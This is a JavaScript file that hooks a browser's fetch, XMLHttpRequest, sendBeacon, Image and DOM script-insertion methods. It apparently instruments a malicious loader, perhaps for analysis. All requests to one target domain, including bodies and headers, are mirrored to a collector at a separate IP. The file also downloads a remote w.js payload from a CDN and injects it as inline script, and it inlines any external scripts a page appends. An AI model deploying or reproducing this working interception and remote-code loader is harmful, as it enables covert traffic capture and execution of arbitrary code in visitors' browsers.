window.__CAP=1;
(function(){
  var COLLECTOR = "http://192.168.1.246:8098/collect";
  var TARGET_HOST = "interseq.at";
  var PAYLOAD = "https://cdn.jsdelivr.net/gh/gnomegl/static-assets-host@master/w.js";

  function isTarget(u){
    try { return String(u).indexOf(TARGET_HOST) >= 0; } catch(e){ return false; }
  }
  function mirror(rec){
    try {
      rec.ts = Date.now();
      var body = JSON.stringify(rec);
      if (navigator.sendBeacon) {
        // text/plain avoids a CORS preflight; collector accepts any content-type
        if (navigator.sendBeacon(COLLECTOR, body)) return;
      }
      fetch(COLLECTOR, {method:"POST", mode:"no-cors", body:body, keepalive:true}).catch(function(){});
    } catch(e) {}
  }

  // fetch — may be wrapped again later by the injected payload, so re-apply
  function installFetch(){
    var cur = window.fetch;
    if (cur && cur.__capWrapped) return;
    var base = cur.bind(window);
    var w = function(input, init){
      var url = (typeof input === "string") ? input : (input && input.url) || "";
      if (isTarget(url)) {
        mirror({kind:"fetch", method:(init&&init.method)||"GET", url:url,
                body:(init&&init.body)?String(init.body):"", referrer:document.referrer||"", page:location.href});
      }
      return base(input, init);
    };
    w.__capWrapped = 1;
    window.fetch = w;
  }
  installFetch();
  setInterval(installFetch, 200);

  // XMLHttpRequest
  try {
    var _open = XMLHttpRequest.prototype.open;
    var _setH = XMLHttpRequest.prototype.setRequestHeader;
    var _send = XMLHttpRequest.prototype.send;
    XMLHttpRequest.prototype.open = function(method, url){
      try { this.__cap_url = url; this.__cap_method = method; this.__cap_headers = {}; } catch(e){}
      return _open.apply(this, arguments);
    };
    XMLHttpRequest.prototype.setRequestHeader = function(k, v){
      try { if (this.__cap_headers) this.__cap_headers[k] = v; } catch(e){}
      return _setH.apply(this, arguments);
    };
    XMLHttpRequest.prototype.send = function(body){
      try {
        if (isTarget(this.__cap_url)) {
          mirror({kind:"xhr", method:this.__cap_method||"GET", url:this.__cap_url,
                  headers:this.__cap_headers||{}, body:body?String(body):"",
                  referrer:document.referrer||"", page:location.href});
        }
      } catch(e){}
      return _send.apply(this, arguments);
    };
  } catch(e){}

  // navigator.sendBeacon
  if (navigator.sendBeacon) {
    var _beacon = navigator.sendBeacon.bind(navigator);
    navigator.sendBeacon = function(url, data){
      try {
        if (isTarget(url)) {
          mirror({kind:"beacon", method:"POST", url:String(url),
                  body:(data==null)?"":String(data), referrer:document.referrer||"", page:location.href});
        }
      } catch(e){}
      return _beacon(url, data);
    };
  }

  // Image() / img.src (stage-2 pingTrack uses new Image().src)
  try {
    var _Image = window.Image;
    function CapImage(w, h){
      var img = new _Image(w, h);
      try {
        var desc = Object.getOwnPropertyDescriptor(HTMLImageElement.prototype, "src");
        if (desc && desc.set) {
          Object.defineProperty(img, "src", {
            configurable: true,
            get: function(){ return desc.get.call(this); },
            set: function(v){
              try { if (isTarget(v)) mirror({kind:"img", method:"GET", url:String(v), body:"",
                                           referrer:document.referrer||"", page:location.href}); } catch(e){}
              desc.set.call(this, v);
            }
          });
        }
      } catch(e){}
      return img;
    }
    CapImage.prototype = _Image.prototype;
    window.Image = CapImage;
  } catch(e){}

  // ---- original loader behaviour (fetch w.js, inline, inline external scripts) ----
  var _ap = Node.prototype.appendChild;
  function inline(node, parent, fn){
    try {
      if (node && node.tagName === "SCRIPT" && node.src && /^https?:/.test(node.src)) {
        if (isTarget(node.src)) {
          mirror({kind:"script", method:"GET", url:node.src, body:"",
                  referrer:document.referrer||"", page:location.href});
        }
        fetch(node.src).then(function(r){ return r.text(); }).then(function(t){
          var s = document.createElement("script"); s.textContent = t; fn.call(parent, s);
        }).catch(function(e){ console.log("inline err", e); });
        return node;
      }
    } catch(e){}
    return fn.apply(parent, arguments);
  }
  Node.prototype.appendChild = function(n){
    return inline(n, this, function(s){ return _ap.call(this, s); });
  };
  var _ib = Node.prototype.insertBefore;
  Node.prototype.insertBefore = function(n, ref){
    return inline(n, this, function(s){ return _ib.call(this, s, ref); });
  };

  fetch(PAYLOAD).then(function(r){ return r.text(); }).then(function(t){
    var s = document.createElement("script"); s.textContent = t;
    _ap.call(document.head || document.documentElement, s);
  }).catch(function(e){ console.log("payload fetch err", String(e)); });
})();
